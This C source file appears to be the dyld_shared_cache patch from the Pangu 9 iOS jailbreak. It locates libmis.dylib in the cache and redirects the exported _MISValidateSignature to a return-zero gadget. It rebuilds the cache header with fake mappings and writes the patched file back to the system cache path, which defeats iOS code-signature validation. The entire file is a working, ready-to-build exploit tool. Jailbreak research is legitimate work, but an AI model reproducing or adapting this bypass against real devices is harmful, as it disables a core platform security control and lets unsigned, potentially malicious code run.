/* haxx_override.c - 64bit dyld_shared_cache hack
 * This is used in pangu 9 (9.0-9.1), and fix in 9.2
 * copyright (c) kok3shidoll & Clarity
 *
 * build : gcc (-DARM64) (-DNOMAIN) haxx_override.c -o haxx_override
 *
 * do not abuse
 *
 */

#include <errno.h>
#include <fcntl.h>
#include <mach-o/loader.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#include "common.h"

static int DecodeUleb128(uint8_t* data, uint64_t* val) {
    uint64_t res = 0;
    int i = 0;
    for (int shift = 0;; shift += 7) {
        uint8_t b = data[i++];
        res |= (uint64_t)(b & 0x7F) << shift;
        if (!(b & 0x80)) {
            break;
        }
    }
    *val = res;
    return i;
}

static int EncodeUleb128(uint64_t val, uint8_t* data, int len) {
    for (int i = 0; i < len; i++) {
        data[i] = (val & 0x7F) | (i + 1 < len ? 0x80 : 0);
        val >>= 7;
    }
    return val ? -1 : 0;
}

static uint32_t findInExportTable(uint8_t* trie, const char* name) {
    uint8_t* node = trie;
    while (1) {
        uint64_t terminalSize;
        int byteCount = DecodeUleb128(node, &terminalSize);

        if (*name == '\0' && terminalSize) {
            uint64_t flags;
            int flagsSize = DecodeUleb128(node + byteCount, &flags);
            return (uint32_t)(node + byteCount + flagsSize - trie);
        }

        uint8_t* p = node + byteCount + terminalSize;
        uint8_t childrenCount = *p++;
        uint8_t* next = NULL;
        uint8_t* emptyEdge = NULL;
        for (int i = 0; i < childrenCount && !next; i++) {
            size_t len = strlen((char*)p);
            uint64_t childOffset;
            int childSize = DecodeUleb128(p + len + 1, &childOffset);
            if (!len) {
                emptyEdge = trie + childOffset;
            } else if (!strncmp(name, (char*)p, len)) {
                name += len;
                next = trie + childOffset;
            }
            p += len + 1 + childSize;
        }
        node = next ? next : emptyEdge;
    }
}

static void fileread(int fd, off_t offset, size_t size, void* buf) {
    pread(fd, buf, size, offset);
}

static int filewrite(int fd, off_t offset, size_t size, void* buf) {
    if (pwrite(fd, buf, size, offset) != (ssize_t)size) {
        ERR("pwrite failed at %llx: %s", (uint64_t)offset, strerror(errno));
        return -1;
    }
    return 0;
}

#ifdef ARM64
static int insn_is_movz_x0_0(uint32_t* i) {
    if (*i == 0xd2800000) {
        return 1;
    }
    return 0;
}

static int insn_is_ret(uint32_t* i) {
    if (*i == 0xd65f03c0) return 1;

    return 0;
}
#else
static int insn_is_mov_x0_0_bx_lr(uint32_t* i) {
    if (*i == 0x47702000) {
        return 1;
    }
    return 0;
}
#endif

static int insn_is_ret0(uint32_t* i) {
#ifdef ARM64
    return insn_is_movz_x0_0(i) && insn_is_ret(i + 1);
#else
    return insn_is_mov_x0_0_bx_lr(i);
#endif
}

struct dyld_cache_header {
    char magic[16];                // e.g. "dyld_v0    i386"
    uint32_t mappingOffset;        // file offset to first dyld_cache_mapping_info
    uint32_t mappingCount;         // number of dyld_cache_mapping_info entries
    uint32_t imagesOffset;         // file offset to first dyld_cache_image_info
    uint32_t imagesCount;          // number of dyld_cache_image_info entries
    uint64_t dyldBaseAddress;      // base address of dyld when cache was built
    uint64_t codeSignatureOffset;  // file offset of code signature blob
    uint64_t codeSignatureSize;    // size of code signature blob (zero means to end of file)
    uint64_t slideInfoOffset;      // file offset of kernel slid info
    uint64_t slideInfoSize;        // size of kernel slid info
    uint64_t localSymbolsOffset;   // file offset of where local symbols are stored
    uint64_t localSymbolsSize;     // size of local symbols information
    uint8_t uuid[16];              // unique value for each shared cache file
};

struct dyld_cache_mapping_info {
    uint64_t address;
    uint64_t size;
    uint64_t fileOffset;
    uint32_t maxProt;
    uint32_t initProt;
};

struct dyld_cache_image_info {
    uint64_t address;
    uint64_t modTime;
    uint64_t inode;
    uint32_t pathFileOffset;
    uint32_t pad;
};

#ifdef ARM64
#define MAGIC MH_MAGIC_64
#define HEADER mach_header_64
#define SEGMENT LC_SEGMENT_64
#define SEGMENT_COMMAND segment_command_64
#define SECTION section_64
#else
#define MAGIC MH_MAGIC
#define HEADER mach_header
#define SEGMENT LC_SEGMENT
#define SEGMENT_COMMAND segment_command
#define SECTION section
#endif

#define MASK 0x3fff

#ifdef NOMAIN
int haxx(void) {
#ifdef ARM64
    char* infile = "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64";
#else
    char* infile = "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_armv7s";
#endif
#else
int main(int argc, char** argv) {
    if (argc != 2) {
        printf("%s <in>\n", argv[0]);
        return 0;
    }

    char* infile = argv[1];
#endif

    const char* libmis = "/usr/lib/libmis.dylib";
    const char* searchStr8 = "/System/Library/Caches/com.apple.xpc/sdk.dylib";

    int status = -1;
    int fd = -1;
    struct dyld_cache_image_info* images = NULL;
    uint8_t* loadCommands = NULL;
    uint8_t* textBuf = NULL;
    uint8_t* exportTable = NULL;
    uint8_t* header_buf = NULL;
    uint8_t* fake_header_buf = NULL;
    uint8_t* fake_data_buf = NULL;

    struct stat file_stat;
    stat(infile, &file_stat);
    size_t image_full_size = file_stat.st_size;

    fd = open(infile, O_RDONLY);
    fcntl(fd, F_NOCACHE, 1);

    struct dyld_cache_header header;
    fileread(fd, 0, sizeof(header), &header);

    DEBUG("magic               : %s", header.magic);
    DEBUG("mappingOffset       : %08x", header.mappingOffset);
    DEBUG("mappingCount        : %u", header.mappingCount);
    DEBUG("imagesOffset        : %08x", header.imagesOffset);
    DEBUG("imagesCount         : %u", header.imagesCount);
    DEBUG("dyldBaseAddress     : %016llx", header.dyldBaseAddress);
    DEBUG("codeSignatureOffset : %016llx", header.codeSignatureOffset);
    DEBUG("codeSignatureSize   : %016llx", header.codeSignatureSize);

    if (header.mappingCount == 6) {
        LOG("Patched dyld_shared_cache detected, bailing out.");
        status = 1;
        goto done;
    }

    struct dyld_cache_mapping_info mapInfo[3];
    fileread(fd, header.mappingOffset, sizeof(mapInfo), mapInfo);

    for (int i = 0; i < 3; i++) {
        DEBUG("dyld_cache_mapping_info [%i]", i);
        DEBUG("address    : %016llx", mapInfo[i].address);
        DEBUG("size       : %016llx", mapInfo[i].size);
        DEBUG("fileOffset : %016llx", mapInfo[i].fileOffset);
        DEBUG("maxProt    : %08x", mapInfo[i].maxProt);
        DEBUG("initProt   : %08x", mapInfo[i].initProt);
    }

    size_t imagesSize = header.imagesCount * sizeof(struct dyld_cache_image_info);
    images = malloc(imagesSize);
    fileread(fd, header.imagesOffset, imagesSize, images);

    int libmisIndex = 0;
    int pathCount = 0;
    for (uint32_t i = 0; i < header.imagesCount; i++) {
        char path[256] = {};
        fileread(fd, images[i].pathFileOffset, sizeof(path) - 1, path);
        if (!strcmp(path, libmis)) libmisIndex = i;
        if (!strcmp(path, searchStr8)) pathCount = i;
    }
    LOG("path name  : %s", libmis);
    LOG("pathCount  : %d", pathCount);

    uint64_t headerSize = images[0].address - mapInfo[0].address;
    uint32_t newImgOffset = header.imagesOffset + 3 * sizeof(struct dyld_cache_mapping_info);
    struct dyld_cache_image_info* libmisImage = &images[libmisIndex];
    uint64_t libmisheaderloc = libmisImage->address - mapInfo[0].address;
    LOG("%s HEADER: %16llx", libmis, libmisImage->address);

    struct HEADER libmisheader;
    fileread(fd, libmisheaderloc, sizeof(libmisheader), &libmisheader);
    loadCommands = malloc(libmisheader.sizeofcmds);
    fileread(fd, libmisheaderloc + sizeof(libmisheader), libmisheader.sizeofcmds, loadCommands);

    struct dyld_info_command* dyc = NULL;
    struct SECTION* text = NULL;
    uint32_t offset = 0;
    for (uint32_t i = 0; i < libmisheader.ncmds; i++) {
        struct load_command* lc = (struct load_command*)(loadCommands + offset);
        if (lc->cmd == LC_DYLD_INFO_ONLY) {
            dyc = (struct dyld_info_command*)lc;
        }
        if (lc->cmd == SEGMENT) {
            struct SEGMENT_COMMAND* seg = (struct SEGMENT_COMMAND*)lc;
            struct SECTION* sect = (struct SECTION*)(seg + 1);
            for (uint32_t j = 0; j < seg->nsects; j++) {
                if (!strncmp(sect[j].segname, SEG_TEXT, sizeof(sect[j].segname)) && !strncmp(sect[j].sectname, SECT_TEXT, sizeof(sect[j].sectname))) {
                    text = &sect[j];
                }
            }
        }
        offset += lc->cmdsize;
    }

    LOG("%s EXPORT TABLE     : %08x", libmis, dyc->export_off);
    LOG("%s EXPORT TABLE SIZE: %08x", libmis, dyc->export_size);

    textBuf = malloc(text->size);
    fileread(fd, text->addr - mapInfo[0].address, text->size, textBuf);

    uint64_t MOV_R0_0__BX_LR = 0;
#ifdef ARM64
    for (uint64_t i = 0; i + 8 <= text->size; i += 4) {  // instruction size
#else
    for (uint64_t i = 0; i + 8 <= text->size; i += 2) {
#endif
        if (insn_is_ret0((uint32_t*)(textBuf + i))) {
            MOV_R0_0__BX_LR = text->addr + i;
            break;
        }
    }
    LOG("RET0 GADGET: %08llx", MOV_R0_0__BX_LR);

    exportTable = malloc(dyc->export_size);
    fileread(fd, dyc->export_off, dyc->export_size, exportTable);

    uint32_t mvsdataaddressoffset = findInExportTable(exportTable, "_MISValidateSignature");
    uint64_t origval;
    int valSize = DecodeUleb128(exportTable + mvsdataaddressoffset, &origval);
    LOG("_MISValidateSignature: %08llx", libmisImage->address + origval);
    LOG("da real offset: %x", mvsdataaddressoffset);
    uint64_t exportTableOffset = dyc->export_off + mvsdataaddressoffset;
    LOG("exportTableOffset: %08llx", exportTableOffset);

    uint64_t toreplace = MOV_R0_0__BX_LR - libmisImage->address;
#ifndef ARM64
    toreplace |= 1;  // thumb
#endif
    uint8_t newval[10];
    if (EncodeUleb128(toreplace, newval, valSize)) {
        ERR("RET0 gadget offset %llx does not fit in %d ULEB128 bytes", toreplace, valSize);
        goto done;
    }
    LOG("NEW VALUE: %llx -> %llx", origval, toreplace);

    uint64_t pad = 0x4000;
    uint64_t dataSize = 0x4000;
    uint64_t newHeaderOffset = (image_full_size & ~MASK) + pad;
    uint64_t newDataOffset = newHeaderOffset + headerSize;
    uint64_t newSize = newDataOffset + dataSize;
    uint64_t dataOffset = exportTableOffset & ~MASK;
    uint64_t patchOffset = exportTableOffset - dataOffset;

    struct dyld_cache_mapping_info* linkedit = &mapInfo[2];
    uint64_t tableBaseSize = dataOffset - linkedit->fileOffset;

    LOG("baseAddr       : %016llx", mapInfo[0].address);
    LOG("imageInfo_base : %016llx", images[0].address);
    LOG("headerSize     : %016llx", headerSize);
    LOG("size           : %zx -> %llx", image_full_size, newSize);

    uint32_t cs_buf[2];
    fileread(fd, header.codeSignatureOffset, sizeof(cs_buf), cs_buf);
    uint32_t cs_length = __builtin_bswap32(cs_buf[1]);
    LOG("codeSignatureSize: %016llx -> %016llx", header.codeSignatureSize, (uint64_t)cs_length);

    header_buf = malloc(headerSize);
    fake_header_buf = malloc(headerSize);
    fake_data_buf = malloc(dataSize);
    fileread(fd, 0, headerSize, header_buf);
    fileread(fd, dataOffset, dataSize, fake_data_buf);

    memcpy(fake_data_buf + patchOffset, newval, valSize);

    memcpy(fake_header_buf, header_buf, headerSize);
    struct dyld_cache_header* fakeHeader = (struct dyld_cache_header*)fake_header_buf;
    fakeHeader->mappingCount = 6;
    fakeHeader->imagesOffset = newImgOffset;
    fakeHeader->codeSignatureSize = cs_length;

    struct dyld_cache_mapping_info* newMap = (struct dyld_cache_mapping_info*)(fake_header_buf + header.mappingOffset);
    newMap[0] = (struct dyld_cache_mapping_info){mapInfo[0].address, headerSize, newHeaderOffset, VM_PROT_READ, VM_PROT_READ};
    newMap[1] = (struct dyld_cache_mapping_info){mapInfo[0].address + headerSize, mapInfo[0].size - headerSize, headerSize, mapInfo[0].maxProt, mapInfo[0].maxProt};
    newMap[2] = (struct dyld_cache_mapping_info){mapInfo[1].address, mapInfo[1].size, mapInfo[1].fileOffset, mapInfo[1].maxProt, mapInfo[1].maxProt};
    newMap[3] = (struct dyld_cache_mapping_info){linkedit->address, tableBaseSize, linkedit->fileOffset, linkedit->maxProt, linkedit->maxProt};
    newMap[4] = (struct dyld_cache_mapping_info){linkedit->address + tableBaseSize, dataSize, newDataOffset, VM_PROT_READ, VM_PROT_READ};
    newMap[5] = (struct dyld_cache_mapping_info){linkedit->address + tableBaseSize + dataSize, linkedit->size - tableBaseSize - dataSize, linkedit->fileOffset + tableBaseSize + dataSize, VM_PROT_READ,
                                                 VM_PROT_READ};
    for (int i = 0; i < 6; i++) {
        LOG("mapping[%d] address: %016llx size: %016llx fileOffset: %016llx prot: %x/%x", i, newMap[i].address, newMap[i].size, newMap[i].fileOffset, newMap[i].maxProt, newMap[i].initProt);
    }

    memcpy(fake_header_buf + newImgOffset, header_buf + header.imagesOffset, headerSize - newImgOffset);
    struct dyld_cache_image_info* newImages = (struct dyld_cache_image_info*)(fake_header_buf + newImgOffset);
    uint32_t addSize = newImgOffset - header.imagesOffset;
    for (uint32_t i = pathCount; i < header.imagesCount; i++) {
        newImages[i].pathFileOffset = images[i].pathFileOffset + addSize;
    }

    close(fd);

    LOG("write: %s", infile);
    fd = open(infile, O_RDWR);
    if (fd < 0) {
        ERR("opening %s: %s", infile, strerror(errno));
        goto done;
    }

    if (fcntl(fd, F_NOCACHE, 1) == -1) {
        ERR("nocache failed %s", strerror(errno));
        goto done;
    }

    if (ftruncate(fd, newSize)) {
        ERR("ftruncate failed %s", strerror(errno));
        goto done;
    }

    if (filewrite(fd, newHeaderOffset, headerSize, header_buf)) goto done;
    if (filewrite(fd, newDataOffset, dataSize, fake_data_buf)) goto done;
    if (fcntl(fd, F_FULLFSYNC) == -1) {
        ERR("fullsync failed %s", strerror(errno));
        goto done;
    }
    if (filewrite(fd, 0, headerSize, fake_header_buf)) goto done;
    if (fcntl(fd, F_FULLFSYNC) == -1) {
        ERR("fullsync failed %s", strerror(errno));
        goto done;
    }

    status = 0;

done:
    if (fd >= 0) close(fd);
    if (images != NULL) free(images);
    if (loadCommands != NULL) free(loadCommands);
    if (textBuf != NULL) free(textBuf);
    if (exportTable != NULL) free(exportTable);
    if (header_buf != NULL) free(header_buf);
    if (fake_header_buf != NULL) free(fake_header_buf);
    if (fake_data_buf != NULL) free(fake_data_buf);
    return status;
}
